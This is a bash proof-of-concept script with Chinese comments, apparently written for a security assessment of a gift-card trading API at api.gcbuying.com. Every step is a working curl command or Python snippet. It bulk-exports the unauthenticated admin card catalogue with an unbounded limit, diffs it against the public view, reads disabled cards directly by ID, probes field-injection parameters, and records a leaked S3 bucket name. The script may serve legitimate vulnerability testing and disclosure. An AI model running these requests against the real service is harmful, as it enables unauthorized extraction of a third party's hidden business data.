#!/usr/bin/env bash
# gcbuying 管理端礼品卡目录接口未鉴权批量导出（+ limit 无上限 / 下架详情可直读）
# 来源: task#19 / finding_id=43 + finding_id=62 ; 类别 unauthorized ; 严重度 medium
# 全程零凭证（无 Cookie / 无 Authorization）
set -u
TARGET="${1:-https://api.gcbuying.com}"
UA="${UA:-Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36}"
CURL="curl -sk --noproxy '*' -m 30 -A $UA"

echo "[0] 管理视图全量导出（limit 无服务端上限）"
$CURL "$TARGET/products/cards/admin?page=1&limit=100000" -o cards_admin.json -w 'code=%{http_code} size=%{size_download}\n'

echo "[0b] 基线（无参数，确认分页语义 per_page=10/last_page=46）"
$CURL "$TARGET/products/cards/admin" -o cards_admin_base.json -w 'code=%{http_code} size=%{size_download}\n'

echo "[1] 公开视图对照"
$CURL "$TARGET/products/cards?page=1&limit=100000" -o cards_pub.json -w 'code=%{http_code} size=%{size_download}\n'

echo "[2] 写方法鉴权基线（期望 401）"
$CURL -X POST "$TARGET/products/cards" -H 'Content-Type: application/json' -d '{}'; echo

python3 - <<'PY'
import json
def load(p):
    try:
        return json.load(open(p))
    except Exception as e:
        return {"err": str(e)}
a, p = load("cards_admin.json"), load("cards_pub.json")
ra = a.get("data") or []
rp = p.get("data") or []
print(f"[admin ] total={a.get('total')} rows={len(ra)} per_page={a.get('per_page')} last_page={a.get('last_page')} disabled={sum(1 for r in ra if r.get('isDisabled'))}")
print(f"[public] total={p.get('total')} rows={len(rp)} disabled={sum(1 for r in rp if r.get('isDisabled'))}")
only = {r["_id"] for r in ra} - {r["_id"] for r in rp}
print(f"[diff  ] admin-only card ids: {len(only)}")
for r in ra:
    if r.get("isDisabled"):
        print("  DISABLED", r.get("_id"), repr(r.get("name")), "rate=", r.get("rate"), "type=", r.get("type"))
PY

echo "[3] 公开详情不校验 isDisabled：按 admin 侧拿到的 _id 直读被隐藏卡种"
ID=$(python3 -c "import json;d=json.load(open('cards_admin.json'));print(next(r['_id'] for r in d['data'] if r.get('isDisabled')))")
$CURL "$TARGET/products/cards/$ID" -w '\n%{http_code} %{size_download}B\n'

echo "[4] 阴性对照：字段注入不生效（应与基线同长度、同 8 键）"
$CURL "$TARGET/products/cards/admin?populate=*&select=codes&fields=stock" -w '\n%{size_download}B\n'
$CURL "$TARGET/products/cards/$ID/codes" -w '\n%{http_code}\n'
$CURL "$TARGET/products/cards/admin/$ID" -w '\n%{http_code}\n'

echo "[5] 附带观测：分类接口的图片 URL 泄露 S3 bucket 名（历史观测 nawab-test）"
$CURL "$TARGET/products/categories" | head -c 400; echo